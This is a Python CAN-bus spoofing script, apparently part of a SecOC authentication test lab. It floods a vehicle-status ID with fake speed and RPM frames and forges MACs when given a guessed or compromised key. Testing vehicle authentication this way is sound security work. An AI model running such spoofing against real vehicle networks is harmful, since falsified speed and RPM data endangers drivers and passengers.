import argparse
import time
import can

from config import CHANNEL, INTERFACE, VEHICLE_STATUS_ID
from secoc import compute_mac


def run(channel=CHANNEL, interface=INTERFACE, fake_speed=250, fake_rpm=8000, forged_key=None):
    bus = can.interface.Bus(channel=channel, interface=interface)

    print("Injecting spoofed speed and RPM frames...")
    print(f"Target: ID {hex(VEHICLE_STATUS_ID)} | Speed={fake_speed} km/h | RPM={fake_rpm}")
    if forged_key:
        print("Using compromised/guessed key for forged SecOC MAC generation.")
    else:
        print("Blind spoofing (no secret key) — SecOC will reject this!")

    freshness = 0

    try:
        while True:
            payload = bytes([
                fake_speed & 0xFF,
                fake_rpm & 0xFF,
                (fake_rpm >> 8) & 0xFF
            ])

            if forged_key:
                mac = compute_mac(forged_key.encode(), VEHICLE_STATUS_ID, freshness, payload)
            else:
                mac = bytes([0xDE, 0xAD, 0xBE, 0xEF])  # Invalid dummy MAC

            msg = can.Message(
                arbitration_id=VEHICLE_STATUS_ID,
                data=[
                    payload[0],
                    payload[1],
                    payload[2],
                    freshness & 0xFF,
                    mac[0],
                    mac[1],
                    mac[2],
                    mac[3]
                ],
                is_extended_id=False
            )

            bus.send(msg)

            print(f"Spoofed Speed={fake_speed} RPM={fake_rpm} | Freshness={freshness} | MAC=0x{mac.hex()}")

            freshness = (freshness + 1) & 0xFF
            time.sleep(0.1)
    except KeyboardInterrupt:
        print("\nSpoofing attack stopped.")
    finally:
        bus.shutdown()


if __name__ == '__main__':
    parser = argparse.ArgumentParser(description='CAN Spoofing Attacker (tests SecOC authentication)')
    parser.add_argument('--channel', default=CHANNEL)
    parser.add_argument('--interface', default=INTERFACE)
    parser.add_argument('--speed', type=int, default=250)
    parser.add_argument('--rpm', type=int, default=8000)
    parser.add_argument('--key', default=None, help='Simulate compromised key')
    args = parser.parse_args()

    run(channel=args.channel, interface=args.interface, fake_speed=args.speed, fake_rpm=args.rpm, forged_key=args.key)